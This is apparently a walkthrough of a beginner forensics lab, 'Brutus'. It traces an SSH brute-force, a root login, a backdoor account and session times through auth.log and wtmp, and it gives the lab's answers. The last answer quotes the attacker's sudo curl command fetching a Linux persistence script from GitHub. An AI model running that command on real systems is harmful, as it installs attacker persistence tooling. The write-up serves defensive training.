---
description: Very easy | DFIR | Sherlock
---

# Brutus

<figure><img src="../../.gitbook/assets/image (1) (1).png" alt=""><figcaption></figcaption></figure>

### Scenario

> In this very easy Sherlock, you will familiarize yourself with Unix auth.log and wtmp logs. We'll explore a scenario where a Confluence server was brute-forced via its SSH service. After gaining access to the server, the attacker performed additional activities, which we can track using auth.log. Although auth.log is primarily used for brute-force analysis, we will delve into the full potential of this artifact in our investigation, including aspects of privilege escalation, persistence, and even some visibility into command execution.

***

### Introduction.

We have been provided by Brutus.zip file which when we unzip it had three files:

* auth.log
* utmp.py
* wtmp

***

### Questions

* **Analyze the auth.log. What is the IP address used by the attacker to carry out a brute force attack?**

To identify the IP used in the brute-force attack, I filtered logs for entries containing “invalid user” or “failed password” that occurred within a very short time window (about one second). That rapid sequence of failures is a strong indicator of automated tools like Hydra or Medusa being used. By narrowing the search to “failed password” entries, I was able to pinpoint the attacker’s IP address: 65.2.161.68.

&#x20;

<figure><img src="../../.gitbook/assets/brutus2.png" alt=""><figcaption></figcaption></figure>

```
65.2.161.68
```



***

* The bruteforce attempts were successful and attacker gained access to an account on the server. What is the username of the account?

To find the successful login, I filtered logs that indicated "Accepted password", keeping in mind the ip address of the attacker, the record showed us that the username was root

<figure><img src="../../.gitbook/assets/brutus3 (1).png" alt=""><figcaption></figcaption></figure>

```
root
```



***

* Identify the UTC timestamp when the attacker logged in manually to the server and established a terminal session to carry out their objectives. The login time will be different than the authentication time, and can be found in the wtmp artifact.

To find the manual login of the attacker, I looked at the "accepted password"  right after the automated attempts. In this case, our auth.log file showed the manual login as 06:32:44&#x20;

<figure><img src="../../.gitbook/assets/brutus4.png" alt=""><figcaption></figcaption></figure>

However, wtmp is used since it records when the attacker had a real terminal session, rather than just logging the moment a password succeeded.

To view the wtmp logs, I had to convert them to a readable format, as they are in binary form. And to do that, I use a python-based tool provided earlier "utm.py".

<figure><img src="../../.gitbook/assets/brutus1.png" alt=""><figcaption></figcaption></figure>

Now I was able to view the timestamp of the attacker's ip successful login

<figure><img src="../../.gitbook/assets/brutus6.png" alt=""><figcaption></figcaption></figure>

```
2024-03-06 06:32:45
```

***

* SSH login sessions are tracked and assigned a session number upon login. What is the session number assigned to the attacker's session for the user account from Question 2?

The session numbers are located immediately after a session is opened. This is normally found in the auth logs&#x20;

<figure><img src="../../.gitbook/assets/brutus7.png" alt=""><figcaption></figcaption></figure>

```
37
```



***

* The attacker added a new user as part of their persistence strategy on the server and gave this new user account higher privileges. What is the name of this account?

I filtered the auth logs with commands such as useradd, ussermod, groupadd. In this case, the attacker used all the commands to add and give permissions to  a user cyberjunkie

<figure><img src="../../.gitbook/assets/brutus8 (1).png" alt=""><figcaption></figcaption></figure>

```
cyberjunkie
```

***

* What is the MITRE ATT\&CK sub-technique ID used for persistence by creating a new account?

The attacker created a local account for persitence, using mitre attack framework we were able to map the local account creation under the persistence technique to be T1136.001

<figure><img src="../../.gitbook/assets/Screenshot 2025-10-28 102534.png" alt=""><figcaption></figcaption></figure>

```
T1136.001
```

***

* What time did the attacker's first SSH session end according to auth.log?

Earlier we had found our session id for ssh login as 37. Therefore, this session id helped us find the logs for the closed ssh login

<figure><img src="../../.gitbook/assets/brutus8.png" alt=""><figcaption></figcaption></figure>

`2024-03-06 06:37:24`

***

1. The attacker logged into their backdoor account and utilized their higher privileges to download a script. What is the full command executed using sudo?

The cyberjunkie account created for persistence was used to download a script using sudo.

<figure><img src="../../.gitbook/assets/last.png" alt=""><figcaption></figcaption></figure>

`/usr/bin/curl https://raw.githubusercontent.com/montysecurity/linper/main/linper.sh`
